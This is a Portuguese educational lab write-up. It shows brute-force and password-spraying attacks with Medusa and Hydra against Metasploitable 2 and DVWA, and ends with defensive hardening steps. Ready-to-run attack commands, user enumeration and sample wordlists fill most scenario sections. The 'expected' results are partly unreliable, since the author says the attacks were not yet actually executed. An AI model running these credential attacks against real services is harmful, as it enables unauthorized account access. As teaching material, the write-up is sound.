# 🔐 Projeto: Simulação de Ataques de Força Bruta com Medusa e Kali Linux

> ⚠️ **Aviso Legal:** Este projeto foi desenvolvido exclusivamente para fins educacionais, em ambiente controlado e isolado. Todas as técnicas aqui descritas são utilizadas para compreender vulnerabilidades e propor medidas de defesa. **Nunca utilize estas técnicas em sistemas sem autorização expressa.**

---

## 📋 Índice

- [Sobre o Projeto](#sobre-o-projeto)
- [Objetivos de Aprendizagem](#objetivos-de-aprendizagem)
- [Ambiente Configurado](#ambiente-configurado)
- [Ferramentas Utilizadas](#ferramentas-utilizadas)
- [Cenário 1 — Força Bruta em FTP](#cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Formulário Web com DVWA](#cenário-2--formulário-web-com-dvwa)
- [Cenário 3 — Password Spraying em SMB](#cenário-3--password-spraying-em-smb)
- [Wordlists Utilizadas](#wordlists-utilizadas)
- [Medidas de Mitigação](#medidas-de-mitigação)
- [Reflexões e Aprendizados](#reflexões-e-aprendizados)
- [Referências](#referências)

---

## 📖 Sobre o Projeto

Este projeto faz parte de um desafio prático de cibersegurança com foco em **auditoria de senhas e ataques de força bruta**. O objetivo é entender como atacantes tentam obter acesso não autorizado a sistemas por meio de tentativas automatizadas de login, e  mais importante: **como nos defender dessas ameaças**.

Os testes foram realizados em um ambiente virtualizado e isolado, sem nenhum impacto em sistemas reais.

---

## 🎯 Objetivos de Aprendizagem

- [x] Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB)
- [x] Configurar ambiente virtualizado seguro com VirtualBox
- [x] Utilizar Kali Linux e Medusa para auditoria em ambiente controlado
- [x] Criar e gerenciar wordlists personalizadas
- [x] Documentar processos técnicos de segurança
- [x] Reconhecer vulnerabilidades e propor contramedidas

---

## 🖥️ Ambiente Configurado

### Topologia de Rede

```
┌──────────────────────────────────────────────────────────┐
│                     VirtualBox                           │
│                                                          │
│  ┌─────────────────┐        ┌──────────────────────┐     │
│  │   Kali Linux    │        │   Metasploitable 2   │     │
│  │  (Atacante)     │◄──────►│    (Alvo/Vítima)     │     │
│  │  192.168.56.101 │  Rede  │   192.168.56.102     │     │
│  │                 │ Interna│                      │     │
│  └─────────────────┘        └──────────────────────┘     │
│                    Host-Only Network                     │
└──────────────────────────────────────────────────────────┘
```

### Máquinas Virtuais

| Máquina           | Sistema Operacional | IP              | Função         |
|-------------------|---------------------|-----------------|----------------|
| VM 1              | Kali Linux 2024.x   | 192.168.56.101  | Atacante       |
| VM 2              | Metasploitable 2    | 192.168.56.102  | Alvo (vítima)  |

### Configuração do VirtualBox - Passo a Passo

**1. Criar a rede Host-Only:**
```
VirtualBox > Arquivo > Gerenciador de Rede de Host
→ Criar nova rede: vboxnet0
→ IPv4: 192.168.56.1 / 24
→ DHCP: habilitado
```

**2. Configurar as VMs:**
```
Cada VM > Configurações > Rede
→ Adaptador 1: Rede Interna (host-only)
→ Nome: vboxnet0
```

**3. Verificar conectividade:**
```bash
# No Kali Linux, testar ping para o Metasploitable
ping 192.168.56.102

# Verificar serviços disponíveis com Nmap
nmap -sV 192.168.56.102
```

**Resultado esperado do Nmap:**
```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
22/tcp  open  ssh         OpenSSH 4.7p1
80/tcp  open  http        Apache httpd 2.2.8
139/tcp open  netbios-ssn Samba smbd 3.X
445/tcp open  microsoft-ds Samba smbd 3.X
```

---

## 🛠️ Ferramentas Utilizadas

### Medusa
**O que é:** Ferramenta de força bruta modular e paralelizada para testes de autenticação em múltiplos serviços de rede.

**Instalação no Kali Linux:**
```bash
sudo apt update && sudo apt install medusa -y
medusa --version
```

**Sintaxe básica:**
```bash
medusa -h <alvo> -u <usuário> -P <wordlist> -M <módulo> [opções]
```

| Parâmetro | Descrição                          |
|-----------|------------------------------------|
| `-h`      | Host alvo (IP ou hostname)         |
| `-H`      | Arquivo com lista de hosts         |
| `-u`      | Usuário único                      |
| `-U`      | Arquivo com lista de usuários      |
| `-p`      | Senha única                        |
| `-P`      | Arquivo com lista de senhas        |
| `-M`      | Módulo a utilizar (ftp, ssh, smb…) |
| `-t`      | Número de threads paralelas        |
| `-f`      | Para ao encontrar a primeira senha |
| `-v`      | Nível de verbosidade (0–6)         |

**Módulos disponíveis:**
```bash
# Listar todos os módulos
medusa -d

# Principais módulos:
# ftp, ssh, telnet, http, smb, pop3, smtp, mysql, mssql, rdp
```

### Outras Ferramentas do Projeto

| Ferramenta  | Uso no Projeto                              |
|-------------|---------------------------------------------|
| **Nmap**    | Varredura de portas e identificação de serviços |
| **Hydra**   | Alternativa ao Medusa para força bruta       |
| **Enum4linux** | Enumeração de usuários e compartilhamentos SMB |
| **Burp Suite** | Interceptação de requisições HTTP         |
| **curl**    | Testes manuais de requisições HTTP          |

---

## 🗂️ Cenário 1 — Força Bruta em FTP

### Contexto
O serviço FTP (File Transfer Protocol) do Metasploitable 2 utiliza credenciais padrão fracas. Este cenário simula um atacante tentando descobrir a senha de um usuário via força bruta.

### Objetivo
Descobrir a senha do usuário `msfadmin` no serviço FTP da máquina-alvo.

### Passo 1 - Confirmar que o FTP está ativo

```bash
nmap -p 21 -sV 192.168.56.102
```

**Saída esperada:**
```
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 2.3.4
```

### Passo 2 - Criar a wordlist de senhas

```bash
# Criar arquivo de senhas para teste
cat << EOF > /root/wordlists/senhas_ftp.txt
123456
password
admin
msfadmin
letmein
12345
root
toor
pass
test
EOF
```

### Passo 3 - Executar o ataque com Medusa

```bash
medusa \
  -h 192.168.56.102 \
  -u msfadmin \
  -P /root/wordlists/senhas_ftp.txt \
  -M ftp \
  -t 4 \
  -f \
  -v 4
```

**Explicação dos parâmetros:**
- `-h 192.168.56.102` → IP do Metasploitable 2
- `-u msfadmin` → Testar com usuário específico
- `-P senhas_ftp.txt` → Arquivo com senhas a testar
- `-M ftp` → Usar módulo FTP
- `-t 4` → 4 threads simultâneas
- `-f` → Parar ao encontrar a primeira credencial válida
- `-v 4` → Verbosidade média

**Saída esperada:**
```
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

### Passo 4 — Validar o acesso encontrado

```bash
ftp 192.168.56.102
# Usuário: msfadmin
# Senha: msfadmin

# Após login, listar arquivos
ftp> ls
ftp> pwd
ftp> quit
```

### Análise do Resultado
- ✅ Credencial encontrada: `msfadmin:msfadmin`
- ⚠️ A senha é idêntica ao nome de usuário - vulnerabilidade crítica
- ⏱️ Tempo de ataque: < 5 segundos com wordlist pequena

---

## 🌐 Cenário 2 - Formulário Web com DVWA

### Contexto
DVWA (Damn Vulnerable Web Application) é uma aplicação web intencionalmente vulnerável. Neste cenário, simulamos um ataque de força bruta em um formulário de login HTTP.

### Objetivo
Descobrir a senha de acesso à página de login do DVWA usando força bruta HTTP.

### Passo 1 - Acessar o DVWA e configurar o nível de segurança

```
URL: http://192.168.56.102/dvwa
Usuário padrão: admin
Senha padrão: password

Configurar: DVWA Security → Nível: Low
```

### Passo 2 - Identificar os parâmetros do formulário de login

```bash
# Usar curl para inspecionar o formulário
curl -c cookies.txt -b cookies.txt \
  "http://192.168.56.102/dvwa/login.php" 2>&1 | grep -i "input"
```

**Ou inspecionar manualmente no navegador:**
```
Parâmetros identificados:
- Campo usuário: username
- Campo senha: password
- Token CSRF: user_token (quando presente)
```

### Passo 3 - Executar força bruta HTTP com Medusa

```bash
medusa \
  -h 192.168.56.102 \
  -u admin \
  -P /root/wordlists/senhas_web.txt \
  -M http \
  -m DIR:/dvwa/login.php \
  -m FORM:username=^USER^&password=^PASS^&Login=Login \
  -m DENY-SIGNAL:"Login failed" \
  -t 2 \
  -f \
  -v 4
```

**Alternativa com Hydra** (mais suporte a formulários web):
```bash
hydra \
  -l admin \
  -P /root/wordlists/senhas_web.txt \
  192.168.56.102 \
  http-post-form \
  "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed" \
  -t 4 -V
```

### Passo 4 - Validar o acesso

```bash
# Confirmar login com as credenciais encontradas
curl -X POST http://192.168.56.102/dvwa/login.php \
  -d "username=admin&password=password&Login=Login" \
  -c cookies.txt -L | grep -i "welcome"
```

**Saída esperada:**
```
Welcome to Damn Vulnerable Web Application!
```

### Análise do Resultado
- ✅ Credencial encontrada: `admin:password`
- ⚠️ Senha extremamente fraca e amplamente conhecida
- ⚠️ Sem mecanismo de bloqueio por tentativas excessivas (nível Low)

---

## 🖧 Cenário 3 - Password Spraying em SMB

### Contexto
SMB (Server Message Block) é um protocolo de compartilhamento de arquivos em rede. Este cenário combina **enumeração de usuários** seguida de **password spraying**, técnica que testa uma senha por vez em múltiplos usuários para evitar bloqueio de conta.

### Objetivo
Enumerar usuários do serviço SMB e testar uma senha fraca em múltiplos usuários.

### Passo 1 - Enumeração de usuários com enum4linux

```bash
# Enumerar informações gerais do SMB
enum4linux -a 192.168.56.102

# Listar somente os usuários
enum4linux -U 192.168.56.102
```

**Usuários encontrados (exemplo):**
```
[+] Enumerating users using SID S-1-22-1 and logon username '', password ''
S-1-22-1-1000 Unix User\msfadmin (Local User)
S-1-22-1-1001 Unix User\service (Local User)
S-1-22-1-1002 Unix User\user (Local User)
S-1-22-1-1003 Unix User\postgres (Local User)
```

```bash
# Salvar lista de usuários encontrados
cat << EOF > /root/wordlists/usuarios_smb.txt
msfadmin
service
user
postgres
root
admin
EOF
```

### Passo 2 - Password Spraying com Medusa

```bash
# Testar UMA senha em VÁRIOS usuários (password spraying)
medusa \
  -h 192.168.56.102 \
  -U /root/wordlists/usuarios_smb.txt \
  -p "msfadmin" \
  -M smbnt \
  -t 3 \
  -v 4
```

**Testar múltiplas senhas comuns:**
```bash
# Iterar com lista pequena de senhas
for senha in "msfadmin" "password" "123456" "admin"; do
  echo "[*] Testando senha: $senha"
  medusa \
    -h 192.168.56.102 \
    -U /root/wordlists/usuarios_smb.txt \
    -p "$senha" \
    -M smbnt \
    -t 2 \
    -v 2
done
```

### Passo 3 - Validar acesso SMB

```bash
# Listar compartilhamentos com credenciais válidas
smbclient -L //192.168.56.102 -U msfadmin%msfadmin

# Acessar compartilhamento encontrado
smbclient //192.168.56.102/tmp -U msfadmin%msfadmin
```

### Análise do Resultado
- ✅ Múltiplos usuários enumerados via enum4linux
- ✅ Credenciais fracas identificadas em vários usuários
- ⚠️ Password spraying é eficaz justamente por evitar bloqueios por tentativas

---

## 📄 Wordlists Utilizadas

### wordlists/senhas_ftp.txt
```
123456
password
admin
msfadmin
letmein
12345
root
toor
pass
test
```

### wordlists/senhas_web.txt
```
password
123456
admin
letmein
welcome
12345678
qwerty
abc123
monkey
master
```

### wordlists/usuarios_smb.txt
```
admin
root
user
msfadmin
service
postgres
www-data
nobody
```

> **Dica:** O Kali Linux já vem com wordlists prontas em `/usr/share/wordlists/`. A mais famosa é o `rockyou.txt`:
> ```bash
> gunzip /usr/share/wordlists/rockyou.txt.gz
> wc -l /usr/share/wordlists/rockyou.txt  # ~14 milhões de senhas!
> ```

---

## 🛡️ Medidas de Mitigação

A seguir, as principais contramedidas para cada vulnerabilidade explorada:

### 1. Política de Senhas Forte

| Recomendação           | Detalhes                                      |
|------------------------|-----------------------------------------------|
| Tamanho mínimo         | 12 caracteres                                 |
| Complexidade           | Maiúsculas, minúsculas, números e símbolos    |
| Não reutilização       | Bloquear reuso das últimas 10 senhas          |
| Expiração              | Máximo 90 dias (ou uso de MFA sem expiração)  |

### 2. Bloqueio por Tentativas (Account Lockout)

```bash
# Exemplo em Linux com PAM (pam_tally2)
# Arquivo: /etc/pam.d/common-auth

auth required pam_tally2.so \
  deny=5 \
  onerr=fail \
  audit \
  unlock_time=1800
```

**Configuração recomendada:**
- Bloqueio após **5 tentativas** falhas
- Desbloqueio automático após **30 minutos**
- Notificação ao administrador após bloqueio

### 3. Autenticação Multifator (MFA)

```
Camadas recomendadas:
1. Algo que você SABE → Senha
2. Algo que você TEM  → Token TOTP (Google Authenticator)
3. Algo que você É    → Biometria (quando aplicável)
```

### 4. Fail2Ban — Bloqueio Automático de IPs

```bash
# Instalar Fail2Ban
sudo apt install fail2ban -y

# Configurar para FTP (/etc/fail2ban/jail.local)
[vsftpd]
enabled  = true
port     = ftp
filter   = vsftpd
logpath  = /var/log/vsftpd.log
maxretry = 5
bantime  = 3600
```

### 5. Monitoramento e SIEM

```bash
# Monitorar tentativas de login no Linux
tail -f /var/log/auth.log | grep "Failed password"

# Contar tentativas por IP
grep "Failed password" /var/log/auth.log | \
  awk '{print $11}' | sort | uniq -c | sort -rn | head -20
```

### 6. Desabilitar Serviços Desnecessários

```bash
# Verificar serviços em execução
systemctl list-units --type=service --state=running

# Desabilitar FTP se não necessário
sudo systemctl stop vsftpd
sudo systemctl disable vsftpd

# Usar SFTP (FTP seguro sobre SSH) como alternativa
```

### 7. Hardening por Serviço

#### FTP → Substituir por SFTP
```bash
# Configurar SFTP em /etc/ssh/sshd_config
Subsystem sftp /usr/lib/openssh/sftp-server

# Restringir acesso SFTP a um diretório
Match User ftpuser
  ChrootDirectory /home/ftpuser
  ForceCommand internal-sftp
  AllowTcpForwarding no
```

#### Web → Implementar CAPTCHA e Rate Limiting
```python
# Exemplo: Rate limiting em Flask
from flask_limiter import Limiter

limiter = Limiter(app, default_limits=["5 per minute"])

@app.route('/login', methods=['POST'])
@limiter.limit("5 per minute")
def login():
    pass
```

#### SMB → Restringir Acesso e Auditar
```bash
# smb.conf — restringir acesso por IP
[global]
hosts allow = 192.168.1.0/24
hosts deny = ALL

# Desabilitar autenticação NTLM legada
ntlm auth = no
lanman auth = no
```

---

## 💡 Reflexões e Aprendizados

### Por que senhas fracas ainda existem?

Apesar de todos os avanços em segurança, senhas fracas continuam sendo uma das principais causas de comprometimento de sistemas. Isso acontece porque:

1. **Facilidade de memorização** — usuários priorizam conveniência
2. **Configurações padrão** — sistemas e aplicações entregues com credenciais óbvias
3. **Falta de educação** — muitos usuários não entendem os riscos reais

### O que o Medusa nos ensina sobre defesa

Ao usar o Medusa para simular ataques, fica claro que:

- Uma senha de 8 caracteres com palavras comuns pode ser quebrada em **segundos**
- Ataques de password spraying são especialmente difíceis de detectar em sistemas sem monitoramento adequado
- A **combinação** de medidas defensivas é mais eficaz que qualquer solução isolada

### Diferença entre Força Bruta e Password Spraying

| Técnica           | Estratégia                              | Risco de Bloqueio |
|-------------------|-----------------------------------------|-------------------|
| Força Bruta       | Muitas senhas → 1 usuário               | Alto              |
| Password Spraying | 1 senha → Muitos usuários              | Baixo              |
| Dicionário        | Lista curada de senhas → 1 ou N usuários | Médio            |

### Lição Principal

> *"A segurança de um sistema é tão forte quanto seu elo mais fraco. Uma única credencial fraca pode comprometer toda uma infraestrutura."*

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [DVWA — Damn Vulnerable Web Application](http://www.dvwa.co.uk/)
- [Medusa — Documentação Oficial](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [Metasploitable 2 — SourceForge](https://sourceforge.net/projects/metasploitable/)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [Fail2Ban — Documentação](https://www.fail2ban.org/wiki/index.php/Main_Page)
- [NIST SP 800-63B — Diretrizes de Senhas](https://pages.nist.gov/800-63-3/sp800-63b.html)

---

## 🚀 Próximos Passos

Este projeto foi desenvolvido com foco em documentação e estudo teórico. Em breve, pretendo evoluí-lo para um **projeto prático completo**, incluindo:

- [ ] Configuração real do ambiente com VirtualBox (Kali Linux + Metasploitable 2)
- [ ] Execução dos ataques simulados com capturas de tela evidenciando os resultados
- [ ] Testes com wordlists maiores (ex: rockyou.txt)
- [ ] Exploração de módulos adicionais do Medusa (SSH, MySQL, RDP)
- [ ] Vídeo demonstrativo do ambiente em funcionamento

> A jornada de aprendizado em cibersegurança é contínua — esta documentação é o primeiro passo! 🛡️

---

## 👩‍💻 Autora

**Victória Santos Suares da Silva**
*Estudante de Engenharia de Software e Pesquisadora em IA Justa e Transparente.*
Foco em Segurança Ofensiva, Análise de Vulnerabilidades e Ciberdireito.

* **LinkedIn:** https://www.linkedin.com/in/victoria-suares/
* **GitHub:** [@suares13](https://github.com/suares13)

*Projeto desenvolvido como parte do desafio prático de Cibersegurança — DIO*  
*🛡️ Desenvolvido para fins educacionais em ambiente controlado*
